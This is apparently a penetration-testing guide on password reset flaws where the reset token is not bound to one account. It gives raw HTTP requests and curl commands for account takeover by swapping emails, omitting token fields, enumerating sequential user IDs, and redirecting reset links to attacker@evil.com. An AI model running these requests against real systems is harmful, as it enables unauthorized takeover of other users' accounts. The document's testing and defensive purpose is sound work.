# Password Reset Token-Account Binding Failures

## Overview

Token-account binding absent or inconsistent → any valid token resets a different account. Root cause: target account derived from attacker-controlled data, not validated token.

Seven patterns:
1. **Email param swap** — attacker's token + victim's email in POST body
2. **Security question IDOR** — multi-step flow trusts client-supplied identity at final step
3. **Email-state-based reset (no token)** — change requires only "pending reset" state
4. **Removing token field bypasses validation** — API treats `resetToken` as optional
5. **Token cross-account swap** — blocked account's token in live account's flow
6. **Token non-expiry + re-send HPP** — token in mutable URL param; modifying `email` triggers new link, bypasses 2FA
7. **IDOR on reset URL** — incremental user ID in URL overridable

---

## Indicators of Vulnerability

- email, username, or user ID appears as writable param in password-change POST body or reset URL
- Multi-step reset flow re-submits identity params at each step
- Sequential user ID in API path (e.g., `/api/members/1234/profile`)
- Reset URL embeds target email as query param (`?email=user@example.com&token=...`)
- Removing field from JSON body produces different response than setting to empty/invalid
- Same error code (`400`) for "wrong token" and "already used token"
- App issues reset tokens for locked/blocked accounts

---

## Variants

### Variant 1: Email Parameter Swap

Server validates token but derives target account from user-supplied email.

```http
POST /login/internalResetPasswordSubmit?Toketoken=VALID_ATTACKER_TOKEN&m=1234&nid=RANDOM HTTP/1.1
Host: target.example.com
Cookie: attacker_session_cookie
Content-Type: application/json

{"email":"victim@example.com","password":"Attacker123!","confirmPassword":"Attacker123!"}
```

---

### Variant 2: Security Question IDOR

Server validates questions against attacker's account but applies reset to identity in final POST.

```http
POST /reset-password HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

# Step A — attacker passes own security questions (legitimate)
loginId=attacker_user&email=attacker@example.com&securityAnswer1=answer1&securityAnswer2=answer2&newPassword=Attacker123!

# Step B — identity swapped to victim (intercepted before forwarding)
loginId=victim_user&email=victim@example.com&securityAnswer1=answer1&securityAnswer2=answer2&newPassword=Attacker123!
```

**Testing:**
```
# 1. Map full reset flow — record every param at every step
# 2. Check if user identifiers appear in later-step requests
# 3. Test if swapping identifiers after verification targets different account
# 4. Check user enumeration via distinct error messages on step 1
```

---

### Variant 3: Email-State-Based Reset

Two-request flow where step 1 verifies token and step 2 performs change as separate request requiring only `email` + "reset pending" state.

```
1. GET  /verify/<UNIQUE-HASH>   → marks email "reset pending"
2. POST /change-password         → accepts email + new password; checks only pending state
```

**Key signal:** Victim's email at step 2 returns `400` (not `403`). Same `400` for already-used token reveals shared state variable.

**Exploitation:**
1. Attacker clicks own link (marks own email "pending")
2. Triggers reset for victim (victim email "pending", victim hasn't clicked)
3. Attacker submits step-2 POST with victim's email
4. Server checks "is victim email pending?" → yes → resets

```http
POST /change-password HTTP/1.1
Host: target.example.com
Content-Type: application/json

{"email":"victim@example.com","password":"Attacker123!","password_confirmation":"Attacker123!"}
```

---

### Variant 4: Removing Token Field Bypasses Validation

`resetToken` validated only when present. Omitting skips validation. Combined with sequential user ID → unauthenticated mass ATO.

```
PATCH /api/members/{numeric_id}/profile
```

```json
// Valid token → 204 No Content (intended)
{"credentials":{"token":"NewPassword123"},"resetToken":{"token":"valid_reset_token_here"}}

// Invalid token → 400 REQUEST_UNAUTHORIZED
{"credentials":{"token":"NewPassword123"},"resetToken":{"token":"invalid"}}

// resetToken field omitted entirely → 204 No Content (BYPASS)
{"credentials":{"token":"NewPassword123"}}
```

**Step 1 — Enumerate users via IDOR:**

```http
GET /api/members/1/profile HTTP/2
Host: target.example.com
```

**Step 2 — Change any user's password without token:**

```http
PATCH /api/members/9001/profile HTTP/2
Host: target.example.com
Content-Type: application/json

{"credentials":{"token":"Attacker123!"}}
```

---

### Variant 5: Token Cross-Account Swap (Lockout Bypass)

Token validated for HMAC/expiry but not verified to belong to the current reset session's account.

1. Trigger N failed logins → account locked
2. Request reset for **blocked** account — server issues token, sends email
3. Copy token from blocked account's email
4. In separate session, initiate reset for **different, non-blocked** account you control
5. Intercept password-change request, replace token with blocked account's token
6. Server resets **blocked** account's password

**Cross-account reuse variant:**
```
# Request reset for victim@example.com → capture T_victim
# Initiate reset for attacker@example.com → intercept change request
# Substitute T_victim for attacker's token → server resets victim's password
```

---

### Variant 6: Token Non-Expiry + Email Parameter in Reset URL

```
https://target.example.com/resetpsswd/email=victim@example.com&token=aknajdnskvbskfv34tr34nj3rrff33grjqw
```

**Attack flow:**
```
# Modify email parameter to attacker-controlled address
https://target.example.com/resetpsswd/email=attacker@evil.com&token=aknajdnskvbskfv34tr34nj3rrff33grjqw

# Server sends NEW reset link to attacker@evil.com, valid for victim's account
# Note: original flow enforced 2FA; re-sent link skipped 2FA check entirely
```

```bash
# Test token expiry
curl -X POST "https://target.example.com/resetpsswd/" \
  -d "email=test@example.com&token=TOKEN&new_password=Test123!"
# Repeat — if succeeds again, token not single-use

# Test email parameter mutability
curl -v "https://target.example.com/resetpsswd/email=attacker@evil.com&token=VALID_TOKEN"
```

**HTTP Parameter Pollution:**
```
POST /resetpsswd HTTP/1.1
Host: target.example.com

email=victim@example.com&email=attacker@evil.com&token=VALID_TOKEN
```

---

### Variant 7: Enumeration Oracle via Verbose Reset Error — No Rate Limiting

Distinct error messages for "identifier not found" vs. "found but ineligible" create enumeration oracle. For eligible accounts, brute-force secondary field (mother's maiden name, DOB) to trigger reset.

**ASP.NET-specific:** WebForms carry stateful hidden fields (`__VIEWSTATE`, `__VIEWSTATEGENERATOR`, `__EVENTVALIDATION`) — harvest from GET response before POST.

---

## Validation

```bash
# 1. Swap email field → does it affect different account?
# 2. Multi-step flows — grep for email, username, user_id, loginId in all POSTs
# 3. Token field removal — delete resetToken key from JSON body entirely
# 4. Sequential IDs — GET /api/members/{1..10000}/profile then PATCH without resetToken
# 5. State-based flows — test step 2 independently of step 1
# 6. Token reuse — use token twice
# 7. Token in URL as param — modify the email field
# 8. Lockout bypass — blocked account token in live account's reset request
```

```bash
# Confirm ATO
curl -c victim_cookies.txt -X POST "https://target.example.com/login" \
  -d "email=victim@example.com&password=Attacker123!"
```

---

## Key Takeaways

- **Token must be sole source of identity.** Never accept user-supplied email/username/ID in password-change request as authoritative account selector.
- **Binding must cover all steps.** Identity confirmed at step N stored server-side, re-used at N+1. Re-accepting client-supplied identity at each step defeats verification.
- **Required fields enforced structurally.** Absent field must reject request — not skip validation.
- **Tokens single-use and account-bound.** Opaque, short-lived, single-use, bound server-side to exactly one account.
- **Account status checked at consumption.** Issuing tokens to locked accounts without re-checking at password-change enables lockout bypass.
- **Test by removing fields, not corrupting them.** Absent-field bypass only found by deleting key from JSON body.

---

## Variant 7 (IDOR on Reset URL): Full ATO

Reset URL contains numeric user ID: `https://target.com/reset-password/0-57-<token>`. Intercept POST, change `id=57` to victim's ID. Server changes victim's password using attacker's token.

```
POST /api/reset-password
{"email": "attacker@example.com", "user_id": 1}
# If server sends reset to user 1 instead of attacker → IDOR
```
